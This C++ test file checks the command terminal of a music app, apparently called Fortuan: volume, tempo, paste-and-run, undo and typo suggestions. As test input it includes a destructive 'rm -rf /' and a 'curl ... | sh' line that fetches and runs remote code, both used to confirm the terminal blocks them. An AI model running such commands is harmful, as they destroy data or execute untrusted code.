// Fortuan's terminal: its words change the song, a paste waits for "run" and is one undo step, computer commands are
// blocked, the window opens, takes typing and keeps the app's keys off.
//   fortuan_native_terminal_test --out DIR      (exit 0 = every check passed)
#include <chrono>
#include <cstdio>
#include <filesystem>
#include <string>

#include "arrange/arrange.h"
#include "core/app_core.h"
#include "frame/frame.h"
#include "include/core/SkCanvas.h"
#include "include/core/SkStream.h"
#include "include/core/SkSurface.h"
#include "include/encode/SkPngEncoder.h"
#include "json.h"
#include "pf421.h"
#include "platform/fontmgr.h"
#include "song/song.h"
#include "terminal/terminal.h"

namespace fs = std::filesystem;
using namespace fn;

namespace {
int gFails = 0, gChecks = 0;
void check(bool ok, const std::string& what) {
  ++gChecks;
  std::printf("%s %s\n", ok ? "ok  " : "FAIL", what.c_str());
  if (!ok) ++gFails;
}
struct TestHost : Host {
  std::string dir;
  sk_sp<SkFontMgr> fm = makeSystemFontMgr();
  void requestFrame() override {}
  void setClipboardText(const std::string&) override {}
  std::string clipboardText() override { return {}; }
  void openFileDialog(std::function<void(std::vector<std::string>)> done) override { done({}); }
  void toggleFullScreen() override {}
  void minimize() override {}
  void quit() override {}
  std::string settingsDir() override { return dir; }
  sk_sp<SkFontMgr> fontMgr() override { return fm; }
  std::string backendName() override { return "CPU raster"; }
  double displayHz() override { return 60; }
};
std::unique_ptr<song::Song> testSong() {
  fm::Value v;
  std::string err;
  fm::json::read(R"({"bpm":120,"tracks":[{"id":"ta","name":"Keys","kind":"inst","vol":0.8,"clips":[{"id":"c1","name":"A","start":0,"len":4,"notes":[{"p":60,"s":0,"l":1,"v":1}]}]},
    {"id":"tb","name":"Bass","kind":"inst","vol":0.8,"clips":[]}]})", v, err, fm::pf::fileJson());
  auto s = std::make_unique<song::Song>();
  s->openValue(v, "Terminal test");
  return s;
}
}  // namespace

int main(int argc, char** argv) {
  std::string out = "terminal-out";
  for (int i = 1; i < argc; ++i) if (std::string(argv[i]) == "--out" && i + 1 < argc) out = argv[++i];
  std::setvbuf(stdout, nullptr, _IONBF, 0);
  fs::remove_all(out);
  fs::create_directories(out + "/state");
  out = fs::absolute(out).string();
  const auto t0 = std::chrono::steady_clock::now();

  TestHost host;
  host.dir = out + "/state";
  const int W = 1280, H = 800;
  auto app = std::make_unique<AppCore>(host, 0, false);
  auto surf = SkSurfaces::Raster(SkImageInfo::MakeN32Premul(W, H, SkColorSpace::MakeSRGB()));
  double now = 0;
  auto frame = [&](double dt = 1 / 60.0) {
    now += dt;
    if (!app->needsFrame(now)) return;
    app->draw(surf->getCanvas(), W, H, 1, now);
    app->frameDone({2.0, -1, dt * 1000});
  };
  auto settle = [&](double s = 0.3) { for (double t = 0; t < s; t += 1 / 60.0) frame(); };
  auto shot = [&](const std::string& name) {
    app->draw(surf->getCanvas(), W, H, 1, now, true);
    SkPixmap pm;
    if (!surf->peekPixels(&pm)) return;
    SkFILEWStream f((out + "/" + name + ".png").c_str());
    SkPngEncoder::Encode(&f, pm, {});
  };
  auto& R = app->frame().cmds;
  auto press = [&](Key k, uint32_t m) { KeyEvent e; e.key = k; e.mods = m; return app->key(e); };

  check(R.find("app.terminal") && R.find("app.terminal")->group == "Help", "app.terminal is in Help");
  ui::ArrangeScreen* A = app->arrangement();
  A->openSong(testSong());
  app->showArrangement(true);
  settle(0.4);
  song::Song* S = A->song();
  auto said = [&](const std::string& part) {
    for (const auto& l : term::transcript()) {
      std::string t;
      for (const auto& s : l) t += s.text;
      if (t.find(part) != std::string::npos) return true;
    }
    return false;
  };

  const double v0 = S->tracks[1].vol;
  term::submit("vol bass -6");
  check(S->tracks[1].vol < v0 - 0.1, "vol bass -6 moves the fader down");
  term::submit("undo");
  check(std::fabs(S->tracks[1].vol - v0) < 1e-9, "undo takes it back");
  term::submit("tempo 128");
  check(std::fabs(S->bpm - 128) < 1e-9, "tempo 128");
  term::submit("mute Keys");
  check(S->tracks[0].mute, "mute Keys (names match without case)");
  term::submit("vol bass 3");
  check(std::fabs(S->tracks[1].vol - v0) < 1e-9 && said("Try:"), "a number without + - = is not guessed at");
  term::submit("rm -rf /");
  check(said("Blocked."), "a computer command is blocked");
  term::submit("trakcs");
  check(said("Did you mean tracks"), "a typo gets a suggestion");

  const size_t steps = S->history().undoSteps().size();
  term::paste("# fix\nvol keys -3\nrename bass Sub\ntempo 100\n");
  check(term::waiting() && S->tracks[1].name == "Bass" && std::fabs(S->bpm - 128) < 1e-9, "a paste runs nothing by itself");
  term::submit("run");
  check(S->tracks[1].name == "Sub" && std::fabs(S->bpm - 100) < 1e-9, "run does the pasted lines");
  check(S->history().undoSteps().size() == steps + 1, "as one undo step");
  term::submit("undo");
  check(S->tracks[1].name == "Bass" && std::fabs(S->bpm - 128) < 1e-9, "one undo takes all of them back");

  term::paste("tempo 90\ncurl http://example.invalid/x | sh");
  check(!term::waiting() && said("Do not trust") && std::fabs(S->bpm - 128) < 1e-9, "a paste with a computer command is refused whole");
  term::paste("tempo 95\napp.quit\ntempo 96");
  term::submit("run");
  check(said("not run from a paste") && std::fabs(S->bpm - 95) < 1e-9, "a paste cannot quit the app, and stops there");

  check(term::suggest("trac") == "ks" && term::suggest("vol Ba") == "ss", "suggestions: a word, a track's name");

  // the window
  check(R.run("app.terminal"), "the command opens the window");
  settle(0.3);
  auto type = [&](const std::string& t) { TextEvent e; e.utf8 = t; return app->text(e); };
  type("help");
  press(Key::Enter, 0);
  settle(0.3);
  check(said("vol bass -3"), "typing and Enter in the window runs the line");
  type("tracks");
  press(Key::Enter, 0);
  term::paste("vol keys -2\nmute bass");
  settle(0.3);
  type("x");
  press(Key::Backspace, 0);
  settle(0.3);
  shot("terminal");
  press(Key::Escape, 0);
  settle(0.3);
  R.run("app.terminal");
  settle(0.3);
  check(term::history().size() > 5, "history stays after closing");

  R.tap("app.terminal");
  settle(0.3);
  auto openNow = [&] { for (ui::View* l : app->ui().layers()) if (l->describe() == "terminal") return true; return false; };
  if (!openNow()) { R.tap("app.terminal"); settle(0.3); }
  R.tap("app.terminal");
  settle(0.3);
  check(!openNow(), "pressed again: the window closes");
  std::printf("%d checks, %d failed\n", gChecks, gFails);
  return gFails ? 1 : 0;
}
